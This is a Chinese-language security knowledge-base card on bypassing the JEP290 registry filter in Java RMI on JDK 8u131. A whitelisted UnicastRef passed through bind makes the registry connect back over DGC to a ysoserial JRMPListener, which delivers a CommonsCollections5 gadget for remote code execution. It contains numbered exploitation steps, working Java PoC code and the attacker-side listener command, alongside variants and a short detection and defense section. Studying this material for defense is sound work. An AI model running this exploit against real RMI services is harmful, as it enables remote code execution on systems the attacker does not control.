---
id: web-java-rmi-jep290-bind-unicastref-dgc-jrmp-listener-bypass
title: JEP290 注册中心过滤器绕过（JDK 8u131）：bind 传白名单类 UnicastRef，引注册中心 DGC 回连恶意 JRMPListener
type: scenario
domain: web
path: web/java/rmi
technique: rmi-jep290-registryfilter-unicastref-bind-dgc-jrmp-bypass
tags:
- java
- rmi
- jrmp
- jep290
- unicastref
- dgc
- deserialization
- bypass
- ysoserial
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V957
  verified_at: '2026-11-18T06:27:17+08:00'
  notes: 已对照原文与关键图核对：图43 registryFilter白名单(String/Number/Remote/Proxy/UnicastRef/RMIClientSocketFactory/RMIServerSocketFactory/ActivationID/UID)与卡片一致；图40 8u131 bind CC5报REJECTED:AnnotationInvocationHandler；图46 TestClient(2222注册中心/3333 JRMPListener)与JRMP端日志Is DGC call+Sending return with payload；图60 DGCImpl_Stub.dirty newCall/invoke/readObject、图61 UnicastRef.invoke→executeCall、图47 bypass原理图均吻合。dedup_review核对成立：lookup卡入口为自实现op2+JRMPClient1(8u141~8u231)，本卡bind入口(8u121~8u141)；unicastremoteobject卡为8u231~8u240 ssf代理链，均非同链，工具duplicate为文本相似误判。未设affected_versions：原文仅测试环境8u131与JEP290版本列表，无明确受影响区间；8u231 leaseFilter/discardRefs细节为原文未展开（与既有卡一致），未独立复现。dup-scan无pair。
url: /docs/web/java/rmi/web-java-rmi-jep290-bind-unicastref-dgc-jrmp-listener-bypass/
draft: false
kb_aliases:
- JEP290 UnicastRef 绕过
- registryFilter 白名单绕过
- bind UnicastRef 反序列化
- DGC 回连 JRMPListener
- RMI filter status REJECTED 绕过
- JDK 8u131 RMI 绕过
---

## 一句话结论

JDK 8u131 的 RMI 注册中心已默认用 JEP290 的 `registryFilter` 白名单过滤 bind/rebind 的反序列化参数（直接传 CommonsCollections 链对象会报 `filter status: REJECTED`），但白名单里包含 `UnicastRef`/`RemoteObjectInvocationHandler` 等 RMI 自身类；把 `RemoteObjectInvocationHandler(UnicastRef(LiveRef(→ 攻击者 JRMP 端口)))` 作为 bind 实参传入，注册中心反序列化后在 `releaseInputStream()` 阶段会以 DGC 客户端身份回连该端点，而 JRMP 端返回数据的反序列化没有过滤器，攻击者 JRMPListener 回一条 CC 链即可 RCE。

## 原理

- **registryFilter 是白名单**：注册中心创建时 `RegistryImpl` 把 `registryFilter` 传给 `UnicastServerRef` 作为 `this.filter`，处理请求前 `unmarshalCustomCallData()` 里调用 `Config.setObjectInputFilter`。默认白名单为 `String`、`Number`、`Remote`、`Proxy`、`UnicastRef`、`RMIClientSocketFactory`、`RMIServerSocketFactory`、`ActivationID`、`UID`，不在其中的类一律 `REJECTED`。原文在 JDK 8u131 上 bind 一个 CommonsCollections5 恶意对象，注册中心侧报 `ObjectInputFilter REJECTED: sun.reflect.annotation.AnnotationInvocationHandler`，流程终止。
- **绕过思路——用白名单里的类承载回连**：`UnicastRef` 本身就在白名单中。构造 `ObjID`、`TCPEndpoint(攻击者IP, JRMP端口)`、`LiveRef(id, te, false)`、`UnicastRef(ref)`，再用 `RemoteObjectInvocationHandler(ref)` 包成 `Remote`，通过动态代理实现 `Registry` 接口后作为 bind 的第二个实参——注册中心反序列化这个对象不会触发任何拒绝。
- **DGC 自动回连**：`RegistryImpl_Skel.dispatch` 在业务方法处理完（抛异常也一样）会执行 `releaseInputStream()`；流关闭触发 `registerRefs()` → `DGCClient.EndpointEntry` 创建 `DGCImpl_Stub` → `makeDirtyCall` → `dirty` 的 `newCall`/`writeObject`/`invoke`，向 UnicastRef 里 `LiveRef` 指定的 `TCPEndpoint` 建立 JRMP 连接，并把对端响应用 `executeCall` 内的 `readObject` 还原。
- **为什么这里没有过滤器**：这条 DGC 客户端路径（`UnicastRef.invoke → executeCall`）在 8u231 之前没有调用 `setObjectInputFilter`，`serialFilter` 为空，`filterCheck` 直接放行；因此攻击者 `ysoserial.exploit.JRMPListener` 返回的 CommonsCollections 序列化串会在注册中心 JVM 内执行。原文日志可见注册中心向 3333 端口发出 `Is DGC call for [[0:0, ...]]`、JRMPListener 侧 `Sending return with payload`。
- **版本边界**：JEP290 自 8u121/7u131/6u141 起对注册中心生效（此时 bind 尚无 checkAccess，本链可直接打）；8u141 起 `checkAccess` 只允许本机来源 bind/rebind/unbind，远程入口需改用 lookup 分支（见关联卡的 8u141~8u231 组合）；8u231 起 `dirty` 增加 `setObjectInputFilter`（leaseFilter 白名单）并在异常分支 `discardRefs()` 清空引用表，`UnicastRef` 回连被切断，需要换用 `UnicastRemoteObject` 自监听类 gadget。
- **与 lookup 组合绕过的区别**：底层都是「白名单类引发回连、JRMP 响应无过滤」，但本卡入口是 bind/rebind 操作本身（8u121~8u141 窗口，registryFilter 已生效而 checkAccess 未生效），不依赖自实现 operation 2 调用；lookup 组合是 8u141 之后 checkAccess 拦住写操作后的替代入口。

## 触发条件

- 目标暴露 RMI Registry 端口（默认 1099，或 JMX/RMI 自定义端口），攻击者可直连。
- JDK 处于 registryFilter 已生效但 DGC 回连未修补的窗口（原文实测 JDK 8u131；原文指出 8u231 起 `dirty` 加入过滤器后该链失效）。
- 注册中心进程 classpath 存在可用 gadget（原文用 CommonsCollections5，因 1.8 下 CC1 不可用）。
- 受害机能出站连接攻击者 JRMP 端口（原文同机演示，实战需目标出网或可达攻击者）。

## 利用步骤

1. 起恶意 JRMP 端点，托管 gadget 与命令：`java -cp ysoserial.jar ysoserial.exploit.JRMPListener 3333 CommonsCollections5 "open -a Calculator"`。
2. 确认目标注册中心端口并与 `LocateRegistry.getRegistry(host, port)` 建立 stub（原文注册中心在 2222）。
3. 构造白名单载荷：`ObjID` + `TCPEndpoint(攻击者IP, 3333)` + `LiveRef` + `UnicastRef` + `RemoteObjectInvocationHandler`，用 `Proxy.newProxyInstance(..., new Class[]{Registry.class}, handler)` 包成 Registry 代理。
4. 调用 `reg.bind("Hello", proxy)`：注册中心反序列化 UnicastRef 对象（命中白名单，不报 REJECTED）。
5. 注册中心 `releaseInputStream()` 触发 DGC dirty 调用，连接攻击者 3333 端口；JRMPListener 回传 CC5 payload，注册中心 JVM 反序列化执行命令。
6. 若目标是 8u141+ 且 bind 被 `checkAccess` 拒绝，改用 lookup 分支的自实现调用组合（关联卡）；若 8u231+，换 UnicastRemoteObject/RMIServerSocketFactory 类绕过。

## PoC

```java
// 原文 TestClient 关键代码（注册中心 2222，JRMPListener 3333）
Registry reg = LocateRegistry.getRegistry("localhost", 2222);
ObjID id = new ObjID(new Random().nextInt());
TCPEndpoint te = new TCPEndpoint("127.0.0.1", 3333);      // JRMPListener 端口
UnicastRef ref = new UnicastRef(new LiveRef(id, te, false));
RemoteObjectInvocationHandler obj = new RemoteObjectInvocationHandler(ref);
Registry proxy = (Registry) Proxy.newProxyInstance(
        TestClient.class.getClassLoader(), new Class[] { Registry.class }, obj);
reg.bind("Hello", proxy);   // 注册中心 readObject(UnicastRef) -> DGC 回连 3333
```

```text
# 攻击端
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 3333 CommonsCollections5 "open -a Calculator"

# 观察：注册中心日志出现 filter status REJECTED 的只有直接传 CC 对象的尝试；
# 传 UnicastRef 时 JRMPListener 打印 Is DGC call / Sending return with payload，命令执行
```

## 变体与关联

- **变体一（lookup 组合）**：8u141~8u231，bind/rebind/unbind 被 `checkAccess` 拦后，改用自实现 operation 2 传 `JRMPClient1`，同样借 `releaseInputStream()` 回连 JRMPListener，见 [[web-java-rmi-registry-lookup-checkaccess-jrmp-bypass]]。
- **变体二（8u231+）**：`dirty` 增加 leaseFilter 并 discardRefs，UnicastRef 回连失效，改用 `UnicastRemoteObject.readObject → TCPTransport.listen → RMIServerSocketFactory` 动态代理回连，见 [[web-java-rmi-jep290-unicastremoteobject-rmiserver-socket-factory-jrmp-bypass]]。
- **平行入口**：JEP290 前可直接 bind 恶意对象打注册中心（[[web-java-rmi-registry-bind-rebind-deserialization]]）；DGC 端口可直接用 JRMPClient 打 dirty（[[web-java-rmi-dgc-jrmpclient-direct-readobject-rce]]）；恶意 JRMP 端也可冒充注册中心反制扫描器（[[web-java-rmi-jrmp-listener-fake-registry-scanner-counterattack]]）。
- **边界**：注册中心进程无 CC 等 gadget 时白名单绕过也执行不了命令；8u231+ 与配置了全局 `jdk.serialFilter` 的环境需另找入口；目标不能出站到 JRMP 端口时改用让目标自开监听的 reexport 类 payload（[[web-java-rmi-yso-jrmp-listener-payload-reexport-port]]）。

## 检测与防御

- **网络侧**：注册中心发起向非业务 IP 高端口的 JRMP 风格 TCP 连接（`JRMI` 魔数 + 序列化流）是 `releaseInputStream()` 回连的强特征；同一注册中心出现「bind 参数为动态代理/UnicastRef 类型」的流量。
- **日志/异常**：注册中心日志出现 `ObjectInputFilter REJECTED`（说明有人尝试直接投 gadget）、`UnicastRef`/`RemoteObjectInvocationHandler` 相关反序列化栈、DGC `dirty` 调用栈。
- **防御**：升级到 8u231+ 并配置 `jdk.serialFilter` 白名单；注册中心不对外暴露（仅跳板机可达）；移除 classpath 中不必要的 gadget 库；对必须保留的 RMI 服务限制出站方向，禁止注册中心主动连接外部高端口。
